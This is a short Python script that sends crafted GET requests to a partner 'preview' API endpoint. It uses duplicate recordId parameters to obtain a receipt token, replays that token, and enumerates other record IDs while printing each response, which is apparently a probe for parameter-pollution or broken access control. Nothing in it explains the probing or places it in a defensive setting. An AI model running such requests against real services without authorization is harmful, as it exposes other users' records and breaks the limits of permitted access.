import sys
sys.path.insert(0,'.')
from lib import sess, req
s=sess()
P='/api/partners/atlas/preview'
tok=req(s,'GET',P+'?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
import urllib.parse as u
q=u.quote(tok)
for t in [P+'?recordId='+q, P+'?recordId=rec-104&recordId='+q, P+'?recordId=rec-104&recordId=TR-9081', P+'?recordId=rec-104&recordId=81A', P+'?recordId=rec-104&recordId=rec-112', P+'?recordId=rec-104&recordId=rec-120', P+'?recordId=rec-104&recordId=rec-121', P+'?recordId=rec-104&recordId=rec-111', P+'?recordId=rec-111', P+'?recordId=rec-121', P+'?recordId=rec-104&recordId=DOC-4402', P+'?recordId=rec-104&recordId=rec-eclipse-772&recordId=rec-eclipse-772']:
    r=req(s,'GET',t); print(r.status_code, t.replace(q,'<TOK>')[:100], r.text[:250])
